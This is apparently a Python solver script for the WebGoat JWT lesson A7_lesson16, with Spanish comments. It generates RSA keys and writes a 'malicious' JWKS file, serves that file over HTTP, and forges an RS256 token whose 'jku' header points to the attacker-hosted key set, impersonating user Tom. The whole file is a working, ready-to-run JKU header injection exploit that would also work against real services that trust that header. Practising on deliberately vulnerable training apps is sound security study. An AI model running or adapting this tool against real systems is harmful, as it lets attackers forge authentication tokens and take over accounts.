#!/usr/bin/env python3
"""All-in-one helper for A7_lesson16 (WebGoat)
Genera claves RSA si faltan, crea `malicius-jwks.json`, arranca un servidor HTTP
y genera un JWT RS256 con cabecera `jku` apuntando al JWKS servido.
"""

import argparse
import os
import threading
import time
import json
from http.server import ThreadingHTTPServer, SimpleHTTPRequestHandler

from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.backends import default_backend

from jwt.jwk import jwk_from_pem as jwt_jwk_from_pem
from jwt import JWT
from jwt.jwk import jwk_from_pem


DEFAULT_PRIVATE = "private.pem"
DEFAULT_PUBLIC = "public_key.pem"
DEFAULT_JWKS = "malicius-jwks.json"


def generate_keys(private_path: str, public_path: str):
    if os.path.exists(private_path) and os.path.exists(public_path):
        print(f"Keys already exist: {private_path}, {public_path}")
        return
    print("Generating RSA key pair (2048 bits)...")
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048, backend=default_backend())
    priv = key.private_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PrivateFormat.TraditionalOpenSSL,
        encryption_algorithm=serialization.NoEncryption(),
    )
    pub = key.public_key().public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo,
    )
    with open(private_path, "wb") as f:
        f.write(priv)
    with open(public_path, "wb") as f:
        f.write(pub)
    print("Keys generated.")


def make_jwks(public_path: str, jwks_path: str, kid: str = None):
    print(f"Creating JWKS from {public_path} -> {jwks_path}")
    pub_pen = open(public_path, "rb").read()
    # Use jwt.jwk.jwk_from_pem to create an RSAJWK and export its public dict
    jwk_obj = jwt_jwk_from_pem(pub_pen)
    try:
        jwk_dict = jwk_obj.to_dict(public_only=True)
    except Exception:
        # fallback: try without public_only
        jwk_dict = jwk_obj.to_dict()
    # Ensure the jwk has the requested kid so signing lookup succeeds
    if kid:
        jwk_dict["kid"] = kid
    key_dict = {"keys": [jwk_dict]}
    with open(jwks_path, "w", encoding="utf-8") as f:
        json.dump(key_dict, f)
    print("JWKS written.")
    return key_dict


class SilentHandler(SimpleHTTPRequestHandler):
    def log_message(self, format, *args):
        pass


def serve_dir(host: str, port: int, directory: str):
    os.chdir(directory)
    server = ThreadingHTTPServer((host, port), SilentHandler)
    print(f"Serving HTTP on {host}:{port} (ctrl-c to stop) ...")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("HTTP server stopped")
    finally:
        server.server_close()


def build_payload(now=None):
    if now is None:
        now = int(time.time())
    payload = {
        "iss": "WebGoat Token Builder",
        "aud": "webgoat.org",
        "iat": now,
        "exp": now + 300,
        "sub": "tom@webgoat.com",
        "username": "Tom",
        "Email": "tom@webgoat.com",
        "Role": ["Cat"],
    }
    return payload


def create_and_sign(private_path: str, jwks_url: str, kid: str = "attacker-key"):
    private = open(private_path, "rb").read()
    # Create header with jku -> jwks_url
    headers = {"alg": "RS256", "jku": jwks_url, "kid": kid}

    payload = build_payload()

    # Use python-jwt API (JWT class)
    jwter = JWT()
    # create a JWK object from PEM
    key = jwk_from_pem(private)
    token = jwter.encode(payload, key=key, alg="RS256", optional_headers=headers)
    return token


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", default="0.0.0.0", help="host to bind HTTP server")
    parser.add_argument("--port", type=int, default=5000, help="port to bind HTTP server")
    parser.add_argument("--dir", default=".", help="directory to serve (jwks file will be here)")
    parser.add_argument("--pool", default="us-east-1_testpool", help="userPoolId-like folder name to create (eg us-east-1_ABC123)")
    parser.add_argument("--no-serve", action="store_true", help="do not start HTTP server (only generate files and token)")
    parser.add_argument("--private", default=DEFAULT_PRIVATE)
    parser.add_argument("--public", default=DEFAULT_PUBLIC)
    parser.add_argument("--jwks", default=DEFAULT_JWKS)
    parser.add_argument("--kid", default="attacker-key")
    args = parser.parse_args()

    # Ensure directory exists
    os.makedirs(args.dir, exist_ok=True)

    # Create pool-specific structure: <dir>/<pool>/.well-known/jwks.json
    pool_dir = os.path.join(args.dir, args.pool)
    well_known_dir = os.path.join(pool_dir, ".well-known")
    os.makedirs(well_known_dir, exist_ok=True)

    priv = os.path.join(pool_dir, args.private)
    pub = os.path.join(pool_dir, args.public)
    jwks = os.path.join(well_known_dir, args.jwks)

    generate_keys(priv, pub)
    make_jwks(pub, jwks, kid=args.kid)

    # JWKS URL should include the pool path, e.g. http://host:port/<pool>/.well-known/jwks.json
    jwks_url = f"http://{args.host}:{args.port}/{args.pool}/.well-known/{os.path.basename(jwks)}"

    if not args.no_serve:
        # Start server thread
        t = threading.Thread(target=serve_dir, args=(args.host, args.port, args.dir), daemon=True)
        t.start()
        # give server a moment
        time.sleep(0.5)

    token = create_and_sign(priv, jwks_url, kid=args.kid)
    print("\nGenerated JWT:\n")
    print(token)
    print("\nJWKS URL:", jwks_url)
    print(f"malicius jwks file saved at: {jwks}")

    if args.no_serve:
        print("Note: server not started (use --no-serve to skip serving).")
    else:
        try:
            # keep main thread alive while server runs
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print("Stopping...")


if __name__ == '__main__':
    main()
